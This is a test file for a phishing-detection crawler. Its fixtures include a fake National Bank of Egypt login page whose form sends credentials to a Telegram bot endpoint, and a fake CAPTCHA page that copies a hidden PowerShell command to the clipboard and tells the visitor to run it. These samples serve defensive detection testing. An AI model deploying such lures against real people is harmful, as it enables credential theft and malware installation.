/* This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at http://mozilla.org/MPL/2.0/. */

// The joined script must judge a page exactly as the command line's own
// modules do. Both run here against one real headless Chromium with every
// address served from a fixture (nothing touches the network). Skipped when
// no Chromium is installed, unless SHIELD_CRAWLER_REQUIRE_BROWSER=1 (CI sets it).

import assert from "node:assert/strict";
import { existsSync } from "node:fs";
import { createRequire } from "node:module";
import { after, before, test } from "node:test";
import { runVisits } from "../../crawler/src/runner.mjs";
import { allowlist, brands, miners } from "../src/data.mjs";
import { bundle } from "../build/bundle.mjs";

let chromium = null;
try {
  chromium = createRequire(new URL("../../crawler/package.json", import.meta.url))("playwright-core").chromium;
} catch {
  // Not installed.
}
const available = (() => {
  try {
    return Boolean(chromium) && existsSync(chromium.executablePath());
  } catch {
    return false;
  }
})();
const skip = !available && process.env.SHIELD_CRAWLER_REQUIRE_BROWSER != "1" ? "no Chromium installed" : false;

const page = (title, body) => ({ status: 200, headers: { "content-type": "text/html; charset=utf-8" }, body: `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title></head><body>${body}</body></html>` });
const filler = "Our team publishes news, guides and offers for customers in Cairo, Riyadh and Dubai every week. ".repeat(4);
const sites = {
  "https://www.clean.example/": () => page("Clean site", `<h1>Welcome</h1><p>${filler}</p>`),
  "https://nbe-secure-login.example/": () =>
    page("National Bank of Egypt - Login", `<h1>Sign in</h1><p>Enter your details.</p><form method="post" action="https://api.telegram.org/bot1:2/sendMessage"><input type="text" name="user" placeholder="User name"><input type="password" name="pass" autocomplete="current-password"><button>Sign in</button></form>`),
  "https://verify-human.example/": () =>
    page("One more step", `<h1>Verify you are human</h1><p>Press Win + R, then Ctrl+V and Enter to finish the verification steps.</p><button id="go">I'm not a robot</button><script>document.getElementById("go").onclick = () => navigator.clipboard.writeText("powershell -w hidden -enc AAAA");</script>`),
};
const fixtures = url => sites[url]?.() ?? null;
const targets = Object.keys(sites).map(url => ({ host: new URL(url).hostname, url, source: "ct" }));

let browser;
before(async () => {
  if (!skip) {
    browser = await chromium.launch();
  }
});
after(async () => {
  await browser?.close();
});

test("the joined script gives the same verdicts as the command line's modules", { skip }, async () => {
  const direct = await runVisits(browser, targets, { brands, allowlist, miners }, { concurrency: 3, fixtures });
  globalThis.__fixtures = fixtures;
  const code = bundle()
    .replace("__INPUT__", () => JSON.stringify({ targets, windowMs: 60_000, concurrency: 3 }))
    .replace("concurrency: __input.concurrency }", "concurrency: __input.concurrency, fixtures: globalThis.__fixtures }");
  const joined = await new Function(`return (${code})`)()({ browser });
  delete globalThis.__fixtures;
  const shape = rows => rows.map(r => [r.host, r.error ?? null, r.result?.verdict, r.result?.score, r.result?.high, (r.result?.signals ?? []).map(x => x.id).sort().join(",")]);
  assert.deepEqual(shape(joined), shape(direct));
  const byHost = Object.fromEntries(joined.map(r => [r.host, r.result]));
  assert.equal(byHost["www.clean.example"].verdict, "clean");
  assert.equal(byHost["nbe-secure-login.example"].verdict, "malicious");
  assert.equal(byHost["verify-human.example"].high, true);
});
